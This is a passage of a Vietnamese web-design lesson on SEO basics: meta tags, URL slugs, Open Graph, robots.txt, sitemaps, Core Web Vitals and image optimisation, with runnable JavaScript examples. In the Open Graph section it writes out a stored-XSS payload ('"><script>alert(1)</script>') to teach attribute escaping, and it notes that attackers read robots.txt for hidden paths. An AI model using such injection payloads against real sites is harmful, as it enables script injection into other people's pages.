<tr><td><code>meta name="robots" content="noindex"</code></td><td>Công cụ tìm kiếm</td><td>"Đừng hiện trang này trong kết quả." Dùng cho trang cảm ơn, trang nội bộ, bản thử nghiệm (staging).</td></tr>
</tbody>
</table>
<p><strong>Độ dài thực tế:</strong> title khoảng 50–60 ký tự, description khoảng 120–160 ký tự (kinh nghiệm thường dùng, không phải luật: Google cắt theo độ rộng pixel chứ không đếm ký tự cố định, nên chữ rộng bị cắt sớm hơn chữ hẹp). Script <code>03-audit.mjs</code> ở phần "Chạy thử từng bước" in sẵn số ký tự của title (trang tốt: 43 ký tự).</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "mô tả meta viết hoàn hảo thì sẽ lên hạng nhất".</strong> Mô tả không đẩy bạn lên hạng. Nó chỉ ảnh hưởng việc người ta có bấm hay không khi bạn đã xuất hiện. Hãy viết cho người đọc: một–hai câu nói trang có gì và vì sao hữu ích. Đừng nhồi từ khoá.</p></div>

<h3>2. Heading, alt và chữ liên kết: làm SEO cũng là làm trợ năng</h3>
<p>Bot đọc trang giống người khiếm thị dùng trình đọc màn hình: nó đi theo <em>cấu trúc</em>. Cùng một thói quen phục vụ cả hai (xem <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-8-tro-nang-xuat-ban">bài 1.8</a>).</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">h1</span><span class="lz-v">Mỗi trang một cái, nói TRANG NÀY là gì. Đây là quy ước chứ không phải luật — nhưng nó giữ dàn ý rõ cho người đọc, đồng đội và bot.</span></div>
<div class="lz-layer"><span class="lz-k">h2, h3 …</span><span class="lz-v">Mục và mục con, theo thứ tự, không nhảy cấp (h1 → h4 là một lỗ hổng trong dàn ý). Muốn chữ nhỏ hơn thì chỉnh bằng CSS, đừng chọn heading thấp hơn.</span></div>
<div class="lz-layer"><span class="lz-k">alt trên &lt;img&gt;</span><span class="lz-v">Mô tả điều bức ảnh kể. Ảnh thuần trang trí để <code>alt=""</code> (rỗng có chủ đích, để trình đọc bỏ qua). <em>Thiếu hẳn</em> thuộc tính alt là chuyện khác và là lỗi.</span></div>
<div class="lz-layer"><span class="lz-k">Chữ liên kết</span><span class="lz-v">"Xem thực đơn đầy đủ của Gác Nhỏ" thay vì "bấm vào đây". Bot dùng chữ liên kết để biết trang đích nói về gì.</span></div>
</div>
<div class="callout warn">Đừng viết <code>alt</code> kiểu "hình ảnh", "photo1.jpg" hay một dãy từ khoá. Hãy mô tả ảnh như bạn kể cho bạn bè qua điện thoại.</div>

<h3>3. URL thân thiện: địa chỉ người đọc được, bot tin được</h3>
<p>So sánh <code>/p?id=8841&amp;c=3</code> với <code>/thuc-don/ca-phe-muoi</code>. Cái thứ hai cho người (và bot) biết nó là gì trước khi mở, dán vào chat nhìn đáng tin, và hiếm khi phải đổi. Thói quen tốt:</p>
<ul>
<li>chữ thường, các từ nối bằng <strong>gạch ngang</strong> (<code>-</code>), không dùng gạch dưới (hướng dẫn của Google khuyên gạch ngang);</li>
<li>không dấu (chữ tiếng Việt trong URL bị mã hoá phần trăm và thành chuỗi khó đọc: xem dòng output cuối bên dưới);</li>
<li>ngắn, mô tả đúng, phản ánh cấu trúc thư mục của site;</li>
<li><strong>ổn định</strong>: nếu buộc phải đổi URL, hãy trả lời URL cũ bằng chuyển hướng vĩnh viễn (HTTP 301) sang URL mới, kẻo liên kết và thứ hạng đã tích luỹ trỏ vào hư không.</li>
</ul>
<p>Chỗ hay vấp của dev Việt: biến tiêu đề thành slug (đoạn cuối của URL). <code>normalize('NFD')</code> tách "à" thành "a" cộng dấu rời để ta xoá, <strong>nhưng chữ "đ" không tách được</strong> nên phải thay bằng tay.</p>
<pre><code class="language-javascript">// Biến tiêu đề tiếng Việt thành URL thân thiện (slug): không dấu, chữ thường, nối bằng gạch ngang.
function slugify(title) {
  return title
    .replace(/đ/g, 'd').replace(/Đ/g, 'D')            // đ KHÔNG tách được bằng normalize → đổi tay
    .normalize('NFD').replace(/[̀-ͯ]/g, '')   // bỏ dấu (các ký tự kết hợp)
    .toLowerCase()
    .replace(/[^a-z0-9]+/g, '-')                        // mọi thứ không phải chữ/số → gạch ngang
    .replace(/^-+|-+$/g, '');                           // cắt gạch ngang đầu/cuối
}
const titles = [
  'Cà phê muối: công thức tại nhà!',
  'Đồ án SWP391 — nhóm 5 người',
  'Học HTML &amp; CSS trong 7 ngày',
  '   Bánh   mì   Sài Gòn   ',
];
for (const t of titles) console.log(JSON.stringify(t) + '  →  /bai-viet/' + slugify(t));
console.log('Quên đổi đ: "' + 'Đồ án'.normalize('NFD').replace(/[̀-ͯ]/g, '') + '" (chữ Đ còn nguyên)');
console.log('URL có dấu bị mã hoá: ' + encodeURI('/thuc-don/cà-phê'));</code></pre>
<p>Chạy bằng <code>node 06-slug.mjs</code>:</p>
<div class="out">"Cà phê muối: công thức tại nhà!"  →  /bai-viet/ca-phe-muoi-cong-thuc-tai-nha
"Đồ án SWP391 — nhóm 5 người"  →  /bai-viet/do-an-swp391-nhom-5-nguoi
"Học HTML &amp; CSS trong 7 ngày"  →  /bai-viet/hoc-html-css-trong-7-ngay
"   Bánh   mì   Sài Gòn   "  →  /bai-viet/banh-mi-sai-gon
Quên đổi đ: "Đo an" (chữ Đ còn nguyên)
URL có dấu bị mã hoá: /thuc-don/c%C3%A0-ph%C3%AA</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — quên chữ "đ".</strong> Thiếu dòng <code>.replace(/đ/g,'d').replace(/Đ/g,'D')</code>, NFD không tách được đ/Đ, nên regex <code>[^a-z0-9]</code> biến nó thành '-'. "Đồ án" ra "o-an" thay vì "do-an". Dòng output "Quên đổi đ" chỉ chứng minh chữ Đ còn nguyên sau NFD. Luôn thử hàm slug với từ có đ.</p></div>

<h3>4. Open Graph: tấm thẻ hiện ra khi bạn dán link</h3>
<p><strong>Open Graph</strong> (giao thức đồ thị mở) là một giao thức nhỏ do Facebook tạo ra (tài liệu ở ogp.me), cho phép trang tự mô tả mình thành một "tấm thẻ". Facebook, Messenger và nhiều ứng dụng chat/mạng xã hội đọc các thẻ <code>meta</code> này để vẽ bản xem trước; theo quan sát thực tế Zalo cũng vậy (chưa có tài liệu chính thức của Zalo, hãy tự thử bằng link mới). Không có thẻ, ứng dụng tự đoán từ nội dung trang, thường đoán dở.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Bạn dán link</span><span class="lz-d">Vào Facebook, Zalo, Messenger hay Slack.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Bot tải HTML</span><span class="lz-d">Từ máy chủ của ứng dụng, không phải từ điện thoại bạn. Bot của Facebook tên là <code>facebookexternalhit</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Đọc thẻ og:</span><span class="lz-d">Tiêu đề, mô tả, ảnh, URL. Thường nó chỉ đọc HTML ban đầu, <strong>không</strong> chờ JavaScript của bạn chạy.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Vẽ thẻ và nhớ lại</span><span class="lz-d">Kết quả được lưu đệm (cache), nên sửa thẻ sau đó có thể chưa thấy đổi ngay.</span></div>
</div>
<p>Bốn thẻ mà giao thức Open Graph ghi là bắt buộc: <code>og:title</code>, <code>og:type</code>, <code>og:image</code>, <code>og:url</code>. Thực tế thêm cả <code>og:description</code>. Vài quy tắc tiết kiệm cho bạn cả buổi chiều:</p>
<ul>
<li>dùng <code>property="og:…"</code> (không phải <code>name=</code>) như giao thức định nghĩa;</li>
<li><code>og:image</code> phải là <strong>URL tuyệt đối</strong> (<code>https://…</code>), và ảnh cỡ khoảng 1200 × 630 px (tỉ lệ xấp xỉ 1,91 : 1) là kích thước an toàn thường dùng;</li>
<li>vì bot thường chỉ đọc HTML đầu tiên, site dựng toàn bộ trang bằng JavaScript trong trình duyệt (client-side rendering — dựng phía máy khách) hay ra thẻ trống. Đó là một lý do các framework như Next.js dựng HTML ngay trên máy chủ;</li>
<li>sửa thẻ xong, hãy bảo nền tảng tải lại: Facebook có công cụ <strong>Sharing Debugger</strong> (gỡ lỗi chia sẻ) với nút "Scrape Again". Theo quan sát thực tế (chưa có tài liệu chính thức của Zalo), Zalo và một số app khác cũng lưu đệm bản xem trước, nên hãy tự thử bằng một link mới.</li>
</ul>
<div class="callout ok"><code>twitter:card</code> (giá trị <code>summary_large_image</code>) là thẻ bổ sung mà X (Twitter) đọc; khi thiếu, X quay về dùng thẻ <code>og:</code>, nên một bộ <code>og:</code> phủ được hầu hết nền tảng.</div>
<h4>Góc kẻ xấu: tiêu đề trang cũng là dữ liệu người dùng nhập</h4>
<p>Nếu tiêu đề do người dùng đặt (chủ shop đặt tên sản phẩm, sinh viên đặt tên bài viết) mà bạn dán thẳng vào <code>&lt;meta content="…"&gt;</code> không thoát ký tự, một dấu nháy kép sẽ đóng thuộc tính và kẻ xấu viết thẻ của riêng họ, kể cả <code>&lt;script&gt;</code>. Đó là stored XSS (cross-site scripting lưu trữ: mã của kẻ xấu chạy trên site của bạn). Cách phòng: <strong>thoát (escape) mọi giá trị đưa vào HTML</strong>. React và Next.js tự làm việc này trong JSX; chuỗi tự ghép bằng tay thì không.</p>
<pre><code class="language-javascript">// Sinh thẻ og:title từ tiêu đề do NGƯỜI DÙNG đặt. Không thoát ký tự → kẻ xấu chèn được thẻ vào &lt;head&gt;.
const escAttr = (s) =&gt; String(s).replace(/&amp;/g, '&amp;amp;').replace(/"/g, '&amp;quot;').replace(/&lt;/g, '&amp;lt;').replace(/&gt;/g, '&amp;gt;');
const unsafe = (title) =&gt; '&lt;meta property="og:title" content="' + title + '"&gt;';
const safe = (title) =&gt; '&lt;meta property="og:title" content="' + escAttr(title) + '"&gt;';

const title = 'Bán áo "hot" "&gt;&lt;script&gt;alert(1)&lt;/script&gt;';
console.log('KHÔNG thoát :', unsafe(title));
console.log('CÓ thoát    :', safe(title));</code></pre>
<div class="out">KHÔNG thoát : &lt;meta property="og:title" content="Bán áo "hot" "&gt;&lt;script&gt;alert(1)&lt;/script&gt;"&gt;
CÓ thoát    : &lt;meta property="og:title" content="Bán áo &amp;quot;hot&amp;quot; &amp;quot;&amp;gt;&amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;"&gt;</div>
<p>Dòng đầu nguy hiểm: tiêu đề đã đóng thuộc tính và một thẻ <code>&lt;script&gt;</code> thật xuất hiện. Dòng hai, cùng chữ đó thành ký tự vô hại (<code>&amp;quot;</code>, <code>&amp;lt;</code>).</p>

<h3>5. robots.txt: tấm biển lịch sự trước cửa, không phải ổ khoá</h3>
<p><strong>robots.txt</strong> là tệp văn bản thuần ở gốc site (<code>https://example.com/robots.txt</code>) nói với bot những đường dẫn nào không nên tải. Luật của nó được viết thành một chuẩn internet (RFC 9309). Các dòng cơ bản:</p>
<pre><code class="language-text">User-agent: *
Disallow: /admin/
Disallow: /tim-kiem

Sitemap: https://example.com/sitemap.xml</code></pre>
<p><code>User-agent</code> chỉ nhóm luật dành cho bot nào (<code>*</code> = mọi bot). <code>Disallow</code> / <code>Allow</code> liệt kê tiền tố đường dẫn. <code>Sitemap</code> trỏ tới sitemap của bạn. Để cụ thể, đây là chương trình khớp luật nhỏ theo ý tưởng của chuẩn: khớp tiền tố, hỗ trợ <code>*</code> và <code>$</code>, và <strong>luật khớp dài nhất thắng</strong> (bằng nhau thì Allow thắng).</p>
<pre><code class="language-javascript">// Mô phỏng cách bot đọc robots.txt (RFC 9309): khớp tiền tố, * và $, luật DÀI NHẤT thắng, hoà thì Allow thắng.
const robotsTxt = [
  'User-agent: *',
  'Disallow: /admin/',
  'Disallow: /tim-kiem',
  'Allow: /admin/tro-giup',
  'Disallow: /*.pdf$',
  '',
  'User-agent: BadBot',
  'Disallow: /',
].join('&#92;n');

function parse(text) {
  const groups = []; let cur = null; let prevWasUA = false;
  for (const raw of text.split('&#92;n')) {
    const line = raw.split('#')[0].trim();
    const i = line.indexOf(':');
    if (i &lt; 0) continue;
    const key = line.slice(0, i).trim().toLowerCase();
    const val = line.slice(i + 1).trim();
    if (key === 'user-agent') {
      if (!prevWasUA) { cur = { agents: [], rules: [] }; groups.push(cur); }
      cur.agents.push(val.toLowerCase()); prevWasUA = true;
    } else if ((key === 'allow' || key === 'disallow') &amp;&amp; cur) {
      cur.rules.push({ type: key, pattern: val }); prevWasUA = false;
    }
  }
  return groups;
}

function toRegex(p) {
  const atEnd = p.endsWith('$');
  const body = (atEnd ? p.slice(0, -1) : p).replace(/[.+?^$()|{}[&#92;]&#92;&#92;]/g, '&#92;&#92;$&amp;').replace(/&#92;*/g, '.*');
  return new RegExp('^' + body + (atEnd ? '$' : ''));
}

function isAllowed(groups, agent, path) {
  const a = agent.toLowerCase();
  const g = groups.find((x) =&gt; x.agents.some((n) =&gt; n !== '*' &amp;&amp; a.includes(n))) || groups.find((x) =&gt; x.agents.includes('*'));
  let best = null;
  for (const r of g.rules) {
    if (r.pattern === '' || !toRegex(r.pattern).test(path)) continue;
    const len = r.pattern.length;
    if (!best || len &gt; best.len || (len === best.len &amp;&amp; r.type === 'allow')) best = { type: r.type, pattern: r.pattern, len };
  }
  if (!best) return { ok: true, why: 'không luật nào khớp' };
  return { ok: best.type === 'allow', why: (best.type === 'allow' ? 'Allow: ' : 'Disallow: ') + best.pattern };
}

const groups = parse(robotsTxt);
const tests = [
  ['Googlebot', '/'], ['Googlebot', '/thuc-don'], ['Googlebot', '/admin/'], ['Googlebot', '/admin/users'],
  ['Googlebot', '/admin/tro-giup'], ['Googlebot', '/tim-kiem?q=abc'], ['Googlebot', '/tai-lieu/de.pdf'],
  ['Googlebot', '/tai-lieu/de.pdf?v=2'], ['BadBot', '/thuc-don'],
];
for (const [agent, path] of tests) {
  const r = isAllowed(groups, agent, path);
  console.log((r.ok ? 'ĐƯỢC ' : 'CHẶN ') + ' ' + agent.padEnd(9) + ' ' + path.padEnd(22) + ' ← ' + r.why);
}</code></pre>
<p>Chạy bằng <code>node 04-robots.mjs</code>:</p>
<div class="out">ĐƯỢC  Googlebot /                      ← không luật nào khớp
ĐƯỢC  Googlebot /thuc-don              ← không luật nào khớp
CHẶN  Googlebot /admin/                ← Disallow: /admin/
CHẶN  Googlebot /admin/users           ← Disallow: /admin/
ĐƯỢC  Googlebot /admin/tro-giup        ← Allow: /admin/tro-giup
CHẶN  Googlebot /tim-kiem?q=abc        ← Disallow: /tim-kiem
CHẶN  Googlebot /tai-lieu/de.pdf       ← Disallow: /*.pdf$
ĐƯỢC  Googlebot /tai-lieu/de.pdf?v=2   ← không luật nào khớp
CHẶN  BadBot    /thuc-don              ← Disallow: /</div>
<p>Đọc output chậm rãi: <code>/admin/tro-giup</code> được vào vì luật Allow (dài hơn) thắng luật Disallow; <code>/tai-lieu/de.pdf</code> bị chặn nhưng <code>/tai-lieu/de.pdf?v=2</code> thì không, vì <code>$</code> nghĩa là "URL kết thúc ở đây".</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — tưởng robots.txt giấu hay bảo vệ được trang.</strong> (1) Nó là lời đề nghị: bot lịch sự nghe, bot xấu bỏ qua. (2) Tệp này công khai, ai cũng đọc được. (3) <code>Disallow</code> chặn việc <em>tải</em>, không chặn việc <em>lập chỉ mục</em>: URL bị chặn vẫn có thể hiện trong tìm kiếm nếu site khác trỏ tới. Muốn trang không hiện trong tìm kiếm, dùng <code>noindex</code> (và đừng chặn nó trong robots.txt, nếu không bot không bao giờ thấy <code>noindex</code>). Muốn bảo vệ trang, bắt đăng nhập ở máy chủ.</p></div>
<div class="callout danger"><strong>Góc kẻ xấu:</strong> một dòng như <code>Disallow: /admin-secret-panel/</code> chính là tấm biển chỉ đường cho kẻ tấn công. Người kiểm thử bảo mật đọc robots.txt từ rất sớm (hướng dẫn kiểm thử web của OWASP có hẳn bước "xem xét các tệp mô tả của máy chủ web"). Đừng bao giờ coi một URL không được liệt kê là bí mật. Một tai nạn kinh điển khác: chép robots.txt của bản thử nghiệm có <code>Disallow: /</code> lên bản chính thức, khiến cả site biến mất khỏi tìm kiếm. Hãy ghi "kiểm tra robots.txt" vào danh sách việc trước khi phát hành.</div>

<h3>6. sitemap.xml: danh sách các trang bạn muốn được tìm thấy</h3>
<p><strong>Sitemap</strong> (bản đồ site) là tệp XML liệt kê các URL quan trọng (và tuỳ chọn lần đổi gần nhất, <code>lastmod</code>). Nó giúp bot khám phá trang nhanh hơn, nhất là trang mới hoặc ít liên kết trỏ tới. Nó <strong>không</strong> đảm bảo được lập chỉ mục. Báo cho bot bằng dòng <code>Sitemap:</code> trong robots.txt hoặc gửi ở Google Search Console (bảng điều khiển miễn phí của Google cho site của bạn). Google dùng <code>lastmod</code> nếu nó trung thực, và bỏ qua <code>priority</code> và <code>changefreq</code>.</p>
<pre><code class="language-javascript">// Sinh sitemap.xml từ danh sách trang. Điểm hay quên: ký tự &amp; trong URL phải viết &amp;amp; trong XML.
const site = 'https://example.com';
const pages = [
  { path: '/', lastmod: '2026-11-01' },
  { path: '/thuc-don/ca-phe-muoi', lastmod: '2026-11-20' },
  { path: '/tim-kiem?loai=ca-phe&amp;gia=thap', lastmod: '2026-10-05' },
  { path: '/lien-he', lastmod: '2026-09-12' },
];
const escXml = (s) =&gt; s.replace(/&amp;/g, '&amp;amp;').replace(/&lt;/g, '&amp;lt;').replace(/&gt;/g, '&amp;gt;').replace(/"/g, '&amp;quot;').replace(/'/g, '&amp;apos;');

const rows = pages.map((p) =&gt;
  '  &lt;url&gt;&#92;n    &lt;loc&gt;' + escXml(site + p.path) + '&lt;/loc&gt;&#92;n    &lt;lastmod&gt;' + p.lastmod + '&lt;/lastmod&gt;&#92;n  &lt;/url&gt;');
const xml = '&lt;?xml version="1.0" encoding="UTF-8"?&gt;&#92;n' +
  '&lt;urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9"&gt;&#92;n' + rows.join('&#92;n') + '&#92;n&lt;/urlset&gt;';

console.log(xml);
console.log('---');
console.log('Số URL: ' + pages.length + ' (một tệp sitemap tối đa 50.000 URL hoặc 50 MB chưa nén)');</code></pre>
<p>Chạy bằng <code>node 05-sitemap.mjs</code>:</p>
<div class="out">&lt;?xml version="1.0" encoding="UTF-8"?&gt;
&lt;urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9"&gt;
  &lt;url&gt;
    &lt;loc&gt;https://example.com/&lt;/loc&gt;
    &lt;lastmod&gt;2026-11-01&lt;/lastmod&gt;
  &lt;/url&gt;
  &lt;url&gt;
    &lt;loc&gt;https://example.com/thuc-don/ca-phe-muoi&lt;/loc&gt;
    &lt;lastmod&gt;2026-11-20&lt;/lastmod&gt;
  &lt;/url&gt;
  &lt;url&gt;
    &lt;loc&gt;https://example.com/tim-kiem?loai=ca-phe&amp;amp;gia=thap&lt;/loc&gt;
    &lt;lastmod&gt;2026-10-05&lt;/lastmod&gt;
  &lt;/url&gt;
  &lt;url&gt;
    &lt;loc&gt;https://example.com/lien-he&lt;/loc&gt;
    &lt;lastmod&gt;2026-09-12&lt;/lastmod&gt;
  &lt;/url&gt;
&lt;/urlset&gt;
---
Số URL: 4 (một tệp sitemap tối đa 50.000 URL hoặc 50 MB chưa nén)</div>
<p>Để ý URL thứ ba: dấu <code>&amp;</code> trong chuỗi truy vấn thành <code>&amp;amp;</code> trong XML. Một <code>&amp;</code> trần làm XML sai và cả tệp có thể bị từ chối. Mọi URL phải tuyệt đối và cùng một site. Một tệp sitemap chứa tối đa 50.000 URL hoặc 50 MB chưa nén; site lớn hơn thì tách ra và liệt kê các phần trong một sitemap index. Đừng đưa vào sitemap những trang <code>noindex</code> hoặc bị chuyển hướng: nó chỉ nên liệt kê trang bạn muốn người ta tìm thấy.</p>

<h3>7. Core Web Vitals: ba con số cho "nhanh, nhạy, ổn định"</h3>
<p><strong>Core Web Vitals</strong> là ba phép đo Google định nghĩa cho trải nghiệm của người truy cập thật. Học chúng như ba câu hỏi:</p>
<table>
<thead><tr><th>Chỉ số</th><th>Câu hỏi nó trả lời</th><th>Tốt</th><th>Cần cải thiện</th><th>Kém</th></tr></thead>
<tbody>
<tr><td><strong>LCP</strong> — Largest Contentful Paint (vẽ nội dung lớn nhất)</td><td>Bao lâu thì thứ to nhất trong màn hình đầu (thường là ảnh chính hoặc tiêu đề lớn) được vẽ xong? "Tải xong chưa?"</td><td>≤ 2,5 giây</td><td>2,5 – 4 giây</td><td>&gt; 4 giây</td></tr>
<tr><td><strong>INP</strong> — Interaction to Next Paint (từ tương tác tới lần vẽ kế)</td><td>Sau một cú bấm, chạm hay gõ phím, bao lâu thì màn hình phản hồi thấy được? "Có phản ứng không?"</td><td>≤ 200 ms</td><td>200 – 500 ms</td><td>&gt; 500 ms</td></tr>
<tr><td><strong>CLS</strong> — Cumulative Layout Shift (dịch bố cục tích luỹ)</td><td>Nội dung đang thấy bị nhảy bất ngờ bao nhiêu? "Có ổn định không?"</td><td>≤ 0,1</td><td>0,1 – 0,25</td><td>&gt; 0,25</td></tr>
</tbody>
</table>
<p>Vài điều nên biết: một trang được xét "tốt" ở một chỉ số khi <strong>phân vị thứ 75</strong> (75th percentile) của các lượt truy cập thật nằm trong khoảng tốt (nghĩa là đa số khách, không chỉ những người may mắn). INP trở thành Core Web Vital từ tháng 3/2024, thay chỉ số cũ tên FID. INP xét mọi cú bấm, chạm, gõ phím trong lượt truy cập và báo cáo xấp xỉ cú chậm nhất; rê chuột và cuộn không tính. CLS bỏ qua các lần dịch xảy ra ngay sau thao tác của chính người dùng (như mở menu).</p>
<h4>LCP gồm bốn phần, để bạn biết sửa chỗ nào</h4>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Phần 1</span><span class="lz-t">Máy chủ phản hồi (TTFB)</span><span class="lz-d">Thời gian đến khi byte HTML đầu tiên về. Máy chủ chậm, không cache, ở xa.</span></div>
<div class="lz-step"><span class="lz-k">Phần 2</span><span class="lz-t">Độ trễ bắt đầu tải tài nguyên</span><span class="lz-d">Thời gian trước khi trình duyệt bắt đầu tải ảnh chính. Ví dụ ảnh được gán muộn bằng JavaScript, hoặc bị đánh dấu lazy.</span></div>
<div class="lz-step"><span class="lz-k">Phần 3</span><span class="lz-t">Thời gian tải tài nguyên</span><span class="lz-d">Việc tải mất bao lâu. Tệp ảnh khổng lồ làm phần này dài.</span></div>
<div class="lz-step"><span class="lz-k">Phần 4</span><span class="lz-t">Độ trễ vẽ phần tử</span><span class="lz-d">Từ lúc tải xong tới lúc có điểm ảnh trên màn hình. CSS hoặc JavaScript chặn render (xem A.2) làm trễ phần này.</span></div>
</div>
<h4>CLS: điểm được tính thế nào</h4>
<p>Một lần dịch bố cục có điểm <em>phần ảnh hưởng × phần quãng đường</em>. Phần ảnh hưởng = các vật di chuyển phủ bao nhiêu màn hình (tính cả vị trí trước và sau); quãng đường = chúng dịch xa bao nhiêu, so với cạnh dài hơn của màn hình. Ví dụ của web.dev: một phần tử phủ nửa màn hình bị đẩy xuống một phần tư chiều cao màn hình. Phần ảnh hưởng = 50% + 25% = 0,75; quãng đường = 0,25; điểm = 0,1875. CLS của trang là <strong>"cửa sổ phiên" tệ nhất</strong> (session window): một nhóm các lần dịch, mỗi lần cách lần trước dưới 1 giây, kéo dài tối đa 5 giây.</p>
<pre><code class="language-javascript">// Core Web Vitals: ngưỡng chính thức (web.dev) + cách tính điểm một lần xê dịch bố cục (CLS).
const LIMITS = {
  LCP: { good: 2.5, poor: 4.0, unit: 's' },    // giây
  INP: { good: 200, poor: 500, unit: 'ms' },   // mili-giây
  CLS: { good: 0.1, poor: 0.25, unit: '' },    // không đơn vị
};
function rate(metric, value) {
  const n = LIMITS[metric];
  if (value &lt;= n.good) return 'TỐT';
  if (value &lt;= n.poor) return 'CẦN CẢI THIỆN';
  return 'KÉM';
}
// CLS = cửa sổ phiên TỆ NHẤT: các lần dịch cách nhau &lt; 1 giây, một cửa sổ dài tối đa 5 giây
function cls(shifts) {
  let best = 0, sum = 0, start = null, last = null;
  for (const s of shifts) {
    if (start === null || s.t - last &gt;= 1 || s.t - start &gt;= 5) { start = s.t; sum = 0; }
    sum += s.score; last = s.t; best = Math.max(best, sum);
  }
  return best;
}

console.log('--- phân loại theo ngưỡng ---');
for (const [c, v] of [['LCP', 2.1], ['LCP', 3.4], ['LCP', 5.2], ['INP', 180], ['INP', 350], ['INP', 620], ['CLS', 0.05], ['CLS', 0.18], ['CLS', 0.4]])
  console.log(c + ' = ' + String(v).padEnd(4) + ' ' + LIMITS[c].unit.padEnd(2) + ' → ' + rate(c, v));

console.log('--- một lần xê dịch ---');
// Phần tử cao nửa khung nhìn bị đẩy xuống 25% chiều cao khung nhìn:
// vùng bị ảnh hưởng = 50% + 25% = 75% → impact 0.75; quãng dịch = 0.25
const score = 0.75 * 0.25;
console.log('impact 0.75 × distance 0.25 = ' + score + ' → ' + rate('CLS', score));

console.log('--- CLS theo cửa sổ phiên ---');
const shifts = [
  { t: 0.8, score: 0.05 }, { t: 1.2, score: 0.04 },   // cửa sổ 1: 0.09
  { t: 6.0, score: 0.07 }, { t: 6.5, score: 0.08 },   // cửa sổ 2: 0.15 (tệ nhất)
  { t: 20, score: 0.02 },                               // cửa sổ 3: 0.02
];
console.log('Tổng mọi lần dịch = ' + shifts.reduce((a, s) =&gt; a + s.score, 0).toFixed(2));
const c = cls(shifts);
console.log('CLS (cửa sổ tệ nhất) = ' + c.toFixed(2) + ' → ' + rate('CLS', c));</code></pre>
<p>Chạy bằng <code>node 07-cwv.mjs</code>:</p>
<div class="out">--- phân loại theo ngưỡng ---
LCP = 2.1  s  → TỐT
LCP = 3.4  s  → CẦN CẢI THIỆN
LCP = 5.2  s  → KÉM
INP = 180  ms → TỐT
INP = 350  ms → CẦN CẢI THIỆN
INP = 620  ms → KÉM
CLS = 0.05    → TỐT
CLS = 0.18    → CẦN CẢI THIỆN
CLS = 0.4     → KÉM
--- một lần xê dịch ---
impact 0.75 × distance 0.25 = 0.1875 → CẦN CẢI THIỆN
--- CLS theo cửa sổ phiên ---
Tổng mọi lần dịch = 0.26
CLS (cửa sổ tệ nhất) = 0.15 → CẦN CẢI THIỆN</div>
<p>Chỉ một banner đẩy trang xuống chừng một phần tư màn hình đã rơi vào "cần cải thiện". Và để ý: tổng mọi lần dịch là 0,26 nhưng CLS báo cáo là 0,15, tức cửa sổ tệ nhất.</p>

<h3>8. Cách đo: dữ liệu phòng thí nghiệm và dữ liệu thực địa</h3>
<p>Có hai loại phép đo, và nhầm lẫn giữa chúng gây ra rất nhiều tranh cãi:</p>
<ul>
<li><strong>Lab data</strong> (dữ liệu phòng thí nghiệm — <strong>Lighthouse</strong>): bạn tự tải trang trong điều kiện giả lập (điện thoại tầm trung, mạng chậm). Lặp lại được, tốt để gỡ lỗi, nhưng chỉ là một vị khách tưởng tượng. Lighthouse có bốn nhóm: Performance (hiệu năng), Accessibility (trợ năng), Best Practices (thực hành tốt), SEO. Vì không có người thật bấm, nó không đo được INP; nó báo <strong>TBT</strong> (Total Blocking Time — tổng thời gian JavaScript chặn luồng chính) làm đại diện.</li>
<li><strong>Field data</strong> (dữ liệu thực địa — <strong>CrUX</strong>, Chrome User Experience Report): số đo từ người dùng Chrome thật đã ghé site, gom trong 28 ngày gần nhất. Đây là con số Google nhìn. Nó chỉ có nếu site đủ nhiều lượt truy cập.</li>
</ul>
<p><strong>PageSpeed Insights</strong> (pagespeed.web.dev) hiện cả hai trên một trang: dữ liệu người dùng thật ở trên (nếu có) và một lượt chạy Lighthouse ở dưới. Chrome DevTools có sẵn Lighthouse (tab "Lighthouse") và bảng <strong>Performance</strong> (hiệu năng) đánh dấu LCP và các lần dịch bố cục trên dòng thời gian.</p>
<div class="callout warn">Điểm SEO 100 của Lighthouse chỉ có nghĩa <em>phần kỹ thuật cơ bản</em> đã đủ (title, description, alt, bot vào được, robots.txt hợp lệ…). Nó không nói nội dung của bạn có đáng lên hạng hay không. Và điểm Performance đo trên laptop mạnh của bạn không phải thứ khách dùng điện thoại rẻ thấy. Hãy chạy trong cửa sổ ẩn danh (Incognito, để tiện ích mở rộng không làm nhiễu) và tin dữ liệu thực địa khi đã có.</div>

<h3>9. Tối ưu ảnh: nguyên nhân thường gặp của cả LCP chậm lẫn CLS cao</h3>
<p>Ở đa số trang, phần tử LCP là một tấm ảnh. Năm thói quen, xếp theo giá trị:</p>
<ol>
<li><strong>Đúng kích thước và định dạng.</strong> Đừng nhét ảnh 4000 điểm ảnh vào ô rộng 600. Định dạng hiện đại WebP và AVIF thường nhỏ hơn JPEG ở chất lượng tương đương; cần hỗ trợ trình duyệt cũ thì dự phòng bằng <code>&lt;picture&gt;</code>. <code>srcset</code> responsive: <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-3-anh-chu-linh-hoat">bài 4.3</a>. Muốn đổi định dạng hàng loạt bằng code, xem <a href="/courses/media-processing">Media Processing (Sharp + FFmpeg)</a>.</li>
<li><strong>Luôn có <code>width</code> và <code>height</code></strong> (kích thước điểm ảnh thật). Trình duyệt sẽ chừa đúng cái hộp trước khi tệp về, nên không có gì nhảy. Đây là cách sửa CLS rẻ nhất. Bạn cũng có thể đặt <code>aspect-ratio</code> trong CSS.</li>
<li><strong>Chỉ lazy-load (tải lười) thứ nằm dưới màn hình đầu</strong>: <code>loading="lazy"</code> cho ảnh ở xa phía dưới. <strong>Không bao giờ</strong> cho ảnh chính: nó làm trễ đúng thứ LCP đang đo.</li>
<li><strong>Báo cho trình duyệt ảnh chính là quan trọng</strong>: <code>fetchpriority="high"</code> trên ảnh LCP để nó được tải sớm. Trình duyệt cũ bỏ qua thuộc tính này nên dùng an toàn.</li>
